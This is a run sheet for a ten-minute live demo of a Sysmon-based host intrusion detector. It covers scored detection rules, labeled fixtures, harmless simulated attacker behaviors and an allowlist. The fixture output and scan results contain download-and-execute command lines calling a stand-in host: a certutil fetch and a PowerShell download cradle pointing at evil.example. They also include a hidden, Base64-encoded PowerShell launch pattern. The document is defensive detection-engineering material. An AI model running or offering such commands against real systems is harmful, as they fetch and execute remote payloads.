# Host Intrusion Detector: 10-minute live demo

A run sheet for showing `hids` live on a Windows laptop with Sysmon
installed. It covers the scored rules, a live scan of this laptop's own
Sysmon log, and the link to the credential auditor:

| Part | What it shows | Speed |
|---|---|---|
| The benchmark | 10 malicious/benign pairs, scored | Instant |
| Fixture scan | All 8 rules firing on labeled events | Instant |
| Live scan | Three harmless "attacks" run on stage, caught in the real Sysmon log | About 1 s |
| Allowlist | Known-good noise hidden, with a count of what was hidden | About 1 s |
| `audit-credentials` | The credential auditor's findings as HIDS risk scores | About 1 s |

Every command and output below was run on this laptop. Process GUIDs, your
user name in paths, and any extra rows from other recent activity will
differ.

## Timeline

| Time | Scene | The point it makes |
|---|---|---|
| 0:00–1:00 | Opening | Most detection tools ask you to trust their rules. I wrote the answer key first. |
| 1:00–3:00 | 1. The benchmark | Every malicious case has a benign twin using the same program, so lazy rules fail. |
| 3:00–4:00 | 2. All 8 rules | Encoded PowerShell, Office spawning a shell, LOLBin downloads and the rest, each with a MITRE ATT&CK ID. |
| 4:00–7:00 | 3. Live attack, live scan | Three harmless behaviors run now, caught in this laptop's own Sysmon log. |
| 7:00–8:15 | 4. The allowlist | The noisiest PowerShell user on my machine was an AI coding agent. |
| 8:15–9:15 | 5. Credentials | One command also covers browser extensions and saved keys. |
| 9:15–10:00 | Wrap-up | Five days of real logs, and the honest limits. |

## Before the audience arrives (about 10 minutes)

You need one **Administrator PowerShell** window: reading the Sysmon log
needs admin rights. (Start menu → type `PowerShell` → **Run as
administrator**.) Make the font big enough for the back row, and widen the
window: command lines are long.

**1. Check Sysmon is running:**

```powershell
Get-Service Sysmon64
```

`Status` should be `Running`. If it isn't installed, see the README,
"Installing Sysmon".

**2. Build the credential auditor's fake laptop** (only for scene 5). Run the
setup block in step 1 of `credential_auditor/docs/demo.md`, in any window.
It creates `%TEMP%\ca-demo\home`, which stays until you delete it. If you
just did that demo, it's already there.

**3. Prepare the admin window.** Paste this block. It works in both Windows
PowerShell 5.1 and PowerShell 7. It defines three helpers: `Show-Pair` prints
one malicious/benign pair from the labeled data, `Invoke-DemoAttack` runs
three harmless behaviors the rules are written to catch, and
`Audit-Credentials` runs `hids audit-credentials` against the fake laptop:

```powershell
cd C:\Work\Internship\host_intrusion_detector
.venv\Scripts\Activate.ps1

$fx = Get-Content tests\fixtures\labeled_events.json -Raw | ConvertFrom-Json
function Show-Pair([string]$Binary) {
    $fx | Where-Object { $_.raw.Image -like "*$Binary*" } |
        Format-Table -AutoSize -Wrap @{ n = "Label"; e = { $_.label } }, @{ n = "Case"; e = { $_.case } }, @{ n = "Command line"; e = { $_.raw.CommandLine } }
}

function Invoke-DemoAttack {
    $t = "$env:TEMP\hids-demo"
    New-Item -ItemType Directory -Force $t | Out-Null
    # 1. Hidden window + Base64-encoded command (it only prints a line).
    #    Start-Process gives it its own console: run directly, -WindowStyle
    #    Hidden would hide this window, which shares the console.
    $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "hello from an encoded command"'))
    Start-Process powershell.exe -ArgumentList "-NoProfile -WindowStyle Hidden -EncodedCommand $enc" -WindowStyle Hidden -Wait -RedirectStandardOutput "$t\enc.txt"
    Get-Content "$t\enc.txt"
    # 2. A copy of PowerShell renamed to updater.exe, run from Temp
    Copy-Item "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe" "$t\updater.exe" -Force
    & "$t\updater.exe" -NoProfile -Command "Write-Output 'renamed copy ran'"
    # 3. A scheduled task, deleted again straight away
    schtasks.exe /create /tn HidsDemo /tr "cmd.exe /c exit" /sc once /st 23:59 /f | Out-Null
    schtasks.exe /delete /tn HidsDemo /f | Out-Null
    "Done: 3 behaviors run."
}

function Audit-Credentials {
    $h = "$env:TEMP\ca-demo\home"
    $saved = $env:Path, $env:USERPROFILE, $env:LOCALAPPDATA, $env:APPDATA
    $env:Path = "C:\Work\Internship\credential_auditor\.venv\Scripts;$env:Path"
    $env:USERPROFILE = $h; $env:LOCALAPPDATA = "$h\AppData\Local"; $env:APPDATA = "$h\AppData\Roaming"
    try { python -m hids.cli audit-credentials }
    finally { $env:Path, $env:USERPROFILE, $env:LOCALAPPDATA, $env:APPDATA = $saved }
}
```

None of the three behaviors downloads anything or changes a setting. Two
things that would make the demo more dramatic are deliberately left out:
`certutil -urlcache` and a PowerShell download cradle. Microsoft Defender
may raise a real alert or block them, and that isn't something to debug on
stage.

**4. Check the live scan works** (this proves the window can read the log):

```powershell
python -m hids.cli scan --max-events 50 | Select-Object -Last 1
```

It should print `Scanned 50 events.` An `Access is denied` error means the
window isn't elevated.

**5. Clear the window** (`cls`) and start.

## The demo

### Opening (0:00–1:00)

Demo notes:
- Sysmon is a free Microsoft tool that logs every process start on Windows,
  with its full command line and its parent process. It's what SOC
  analysts read most of the day.
- `hids` reads those logs and flags behavior attackers rely on: hidden
  encoded PowerShell, Word starting a shell, built-in Windows tools used to
  download payloads, new scheduled tasks, renamed system binaries.
- Most detection tools ask you to trust that their rules work. I wanted to
  measure mine, so I wrote the answer key first.

### Scene 1: the benchmark (1:00–3:00)

```powershell
python -m hids.cli benchmark
```
```
Cases: 20  TP=10  FP=0  FN=0
Precision: 1.00  Recall: 1.00  F1: 1.00
```

Demo notes: a perfect score on 20 cases I wrote proves less than it seems,
so what matters is how the cases are built. Every malicious case has a
benign twin that uses the same program:

```powershell
Show-Pair certutil
```
```
Label     Case                                                          Command line
-----     ----                                                          ------------
malicious certutil abused to download a payload                         certutil.exe -urlcache -split -f
                                                                        http://evil.example/payload.exe payload.exe
benign    certutil used for its normal purpose, verifying a certificate certutil.exe -verify C:\certs\client.cer
```

Demo notes: a rule that just says "certutil ran" catches the first and
fires on the second too, and that's how real alerting drowns analysts. The
rule has to find the download *in the command line*. The benchmark also
checks that the *intended* rule fired, not just any rule.

### Scene 2: all 8 rules (3:00–4:00)

The same labeled events, as a normal scan:

```powershell
python -m hids.cli scan tests\fixtures\labeled_events.json
```
```
[score 18] C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  (process_guid=p3)
    - POWERSHELL_DOWNLOAD_CRADLE (severity 8, T1059.001): PowerShell downloads and executes code on its command line: 'powershell.exe -Command "Invoke-Expression (New-Object Net.WebClient).DownloadString(\'http://evil.example/x.ps1\')"'
    - OFFICE_SPAWNED_SHELL (severity 10, T1566.001): winword.exe spawned powershell.exe (classic macro/exploit dropper chain): '...'

[score 8] C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  (process_guid=p1)
    - ENCODED_POWERSHELL (severity 8, T1059.001): PowerShell launched with obfuscation/execution-bypass flags: 'powershell.exe -nop -w hidden -enc SQBFAFgA...'

[score 8] C:\Windows\System32\cmd.exe  (process_guid=p5)
    - BROWSER_SPAWNED_SHELL (severity 8, T1189): chrome.exe spawned cmd.exe: 'cmd.exe /c C:\\Users\\<user>\\Downloads\\invoice.exe'

[score 8] C:\Windows\System32\certutil.exe  (process_guid=p7)
    - LOLBIN_DOWNLOAD (severity 8, T1105): certutil.exe used to fetch remote content: 'certutil.exe -urlcache -split -f http://evil.example/payload.exe payload.exe'
...
[score 3] C:\Users\<user>\Downloads\free_giftcard_generator.exe  (process_guid=p9)
    - EXEC_FROM_TEMP (severity 3, T1204): Executable launched from a temp/download path: 'C:\\Users\\<user>\\Downloads\\free_giftcard_generator.exe'

Scanned 20 events.
```

Demo notes:
- Findings are grouped per process and ranked by a summed risk score. The
  top one is a Word document starting PowerShell that downloads and runs a
  script: two rules on one process, so it scores 18.
- Each finding carries its MITRE ATT&CK technique ID, the shared vocabulary
  SOC teams use.
- Only the 10 malicious events appear. The 10 benign twins produced nothing.

### Scene 3: live attack, live scan (4:00–7:00)

Now on this laptop's real Sysmon log. Run the three behaviors:

```powershell
Invoke-DemoAttack
```
```
hello from an encoded command
renamed copy ran
Done: 3 behaviors run.
```

Demo notes, while pointing at the function: a hidden PowerShell window
running a Base64-encoded command, a copy of PowerShell renamed to
`updater.exe` and run from the Temp folder, and a scheduled task. All three
are common attacker moves, and all three are harmless here: the encoded
command only prints a line, and the task is deleted straight away.

Scan the newest events in the live log:

```powershell
python -m hids.cli scan --max-events 100
```
```
[score 14] C:\Users\<you>\AppData\Local\Temp\hids-demo\updater.exe  (process_guid={…})
    - ENCODED_POWERSHELL (severity 3, T1059.001): PowerShell launched with only -NoProfile/-NonInteractive (routine on their own): '"C:\\Users\\<you>\\AppData\\Local\\Temp\\hids-demo\\updater.exe" -NoProfile -Command "Write-Output \'renamed copy ran\'"'
    - EXEC_FROM_TEMP (severity 3, T1204): Executable launched from a temp/download path: 'C:\\Users\\<you>\\AppData\\Local\\Temp\\hids-demo\\updater.exe'
    - RENAMED_SYSTEM_BINARY (severity 8, T1036.003): powershell.exe running under another name: 'C:\\Users\\<you>\\AppData\\Local\\Temp\\hids-demo\\updater.exe'

[score 8] C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  (process_guid={…})
    - ENCODED_POWERSHELL (severity 8, T1059.001): PowerShell launched with obfuscation/execution-bypass flags: '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAGgAZQBsAGwAbwAgAGYAcgBvAG0AIABhAG4AIABlAG4AYwBvAGQAZQBkACAAYwBvAG0AbQBhAG4AZAAiAA=='

[score 6] C:\Windows\System32\schtasks.exe  (process_guid={…})
    - SCHEDULED_TASK_CREATED (severity 6, T1053.005): schtasks.exe /create invoked: '"C:\\Windows\\system32\\schtasks.exe" /create /tn HidsDemo /tr "cmd.exe /c exit" /sc once /st 23:59 /f'

Scanned 100 events.
```

Demo notes:
- **All three caught.** The renamed copy is the top finding: Sysmon records
  each program's *original* file name from inside the file, which doesn't
  change when it's renamed. The rule compares the two names.
- **The encoded command decodes to something harmless.** Prove it:

```powershell
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String("VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAGgAZQBsAGwAbwAgAGYAcgBvAG0AIABhAG4AIABlAG4AYwBvAGQAZQBkACAAYwBvAG0AbQBhAG4AZAAiAA=="))
```
```
Write-Output "hello from an encoded command"
```

Demo notes: the rule doesn't decode it and judge the content. Legitimate
software rarely hides a command in Base64 behind a hidden window, so the
flags alone are worth an analyst's look.
- **Severity is weighted.** `-NoProfile` on its own is routine in ordinary
  scripts, so it's Low (3), and it ranks with the noise. Hidden window plus
  encoded command is High (8).
- Other rows may appear from whatever else ran in the last minute. That's
  the next scene.

### Scene 4: the allowlist (7:00–8:15)

Demo notes: I ran this on five days of my own dev workstation's logs: 38,060
events, 13,609 process starts. Nothing malicious, but plenty of noise, and
the noisiest PowerShell user on the machine was the AI coding agent I was
working with. It starts its shells with the same policy-bypass and
Base64-encoded flags this rule looks for.

The fix is an allowlist of exact known-good command lines:

```powershell
python -m hids.cli scan --max-events 300 --allowlist allowlist.example.json | Select-Object -Last 5
```

If the agent or VS Code ran recently, the end of the report looks like this:

```
Suppressed by allowlist (6 findings):
        6  Claude Code: shell tool launcher

Scanned 300 events.
```

Demo notes:
- **Suppression is never silent.** The report always says how many findings
  each entry hid. If an entry suddenly hides hundreds, something changed.
- **Entries match the full command line exactly**, not a keyword. Both gaps
  I found in the real logs came from legitimate tools changing slightly in
  an update (the agent moved to PowerShell 7, VS Code changed its quoting).
  An exact match fails safe: the gap shows up as a false alarm instead of
  hiding something.
- `pwsh.exe` is only trusted from its normal install folders. The same
  command line from anywhere else is still flagged.

### Scene 5: credentials (8:15–9:15)

Process behavior is half the picture. The other half is what's lying around
to steal. `hids audit-credentials` runs my credential auditor and converts its
findings to HIDS risk scores. Here it scans the fake laptop from the
credential auditor's demo, not this one:

```powershell
Audit-Credentials | Select-Object -First 14
```
```
[score 10] extension_permission_combo: Extension 'Session Sync Pro' has a dangerous permission combination
    location: chrome:Default:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
    detail:   Permissions ['cookies', 'webRequest'] together: Combined cookie + network access can exfiltrate session tokens.
    fix:      Treat this extension as high-risk; verify its publisher and necessity, or remove it.

[score 10] extension_permission_combo: Extension 'Session Sync Pro' has a dangerous permission combination
    ...

[score 10] extension_blocklisted: Extension 'Telegram Multi-account' matches a known-malicious extension ID
    location: chrome:Default:obifanppcpchlehkjipahhphbcbjekfa
    detail:   'Telegram Multi-account' -- steals active Telegram Web session, transmitted to attacker C2 every 15s (Socket.dev, 2026)
```

Demo notes: two separate tools, one command and one scoring scale. The
bridge runs `credaudit --json` and reads its output, so either tool can
change internally without breaking the other.

### Wrap-up (9:15–10:00)

Demo notes:
- 8 rules, 20 labeled cases scored at 1.00 precision and recall, 132 tests,
  CI on Linux and Windows.
- On five days of real logs: no behavior-rule hits, two allowlist gaps found
  and fixed, and every remaining finding traced to its cause and written up
  in `DETAIL.md`.
- The limits: the benchmark is small and I wrote it, so it proves the rules
  work as designed, not that they'd catch a real attacker. Each rule looks
  at one event at a time. Linking events, such as a program from Downloads
  that then creates a scheduled task, is the next step on the roadmap.

## If something goes wrong

| Symptom | Cause | What to do |
|---|---|---|
| `error: wevtutil could not read 'Microsoft-Windows-Sysmon/Operational': Access is denied` | The window isn't elevated | Open PowerShell with **Run as administrator** and paste the setup block again. |
| `.venv\Scripts\Activate.ps1 cannot be loaded because running scripts is disabled` | The admin window has a stricter execution policy | `Set-ExecutionPolicy -Scope Process Bypass`, then activate again. It only lasts for this window. |
| Scene 3 doesn't show one of the three | Older events pushed them out of the newest 100, or Sysmon's config doesn't log that process | Rerun with `--max-events 500`. If still missing, check `Get-Service Sysmon64`. |
| Scene 3 shows many extra rows | Something else ran PowerShell recently (VS Code, an AI agent, an installer) | Keep going: it leads straight into scene 4. |
| Scene 4 shows no `Suppressed by allowlist` section | Nothing the allowlist covers ran in the last 300 events | Talk through the numbers from the five-day scan; they're in the demo notes. |
| `Audit-Credentials` says `credaudit is not installed or not on PATH` | The credential auditor's venv is missing | In a normal window: `cd C:\Work\Internship\credential_auditor; python -m venv .venv; .venv\Scripts\pip install -e .` |
| `Audit-Credentials` prints `No findings.` | The fake laptop doesn't exist | Do step 2 of the setup. |
| The admin window vanishes when `Invoke-DemoAttack` runs | An old copy of the helper ran `powershell -WindowStyle Hidden` in the same console, which hid the window | Kill the hidden `powershell` process in Task Manager, open a new admin window, and paste the setup block again |
| `Invoke-DemoAttack` leaves a `HidsDemo` task behind | The delete was interrupted | `schtasks /delete /tn HidsDemo /f` |

## Afterwards

The renamed PowerShell copy is in `%TEMP%\hids-demo`, and the fake laptop is
in `%TEMP%\ca-demo`. Delete both when you're done; the scheduled task is
already gone:

```powershell
Remove-Item -Recurse -Force "$env:TEMP\hids-demo", "$env:TEMP\ca-demo"
```
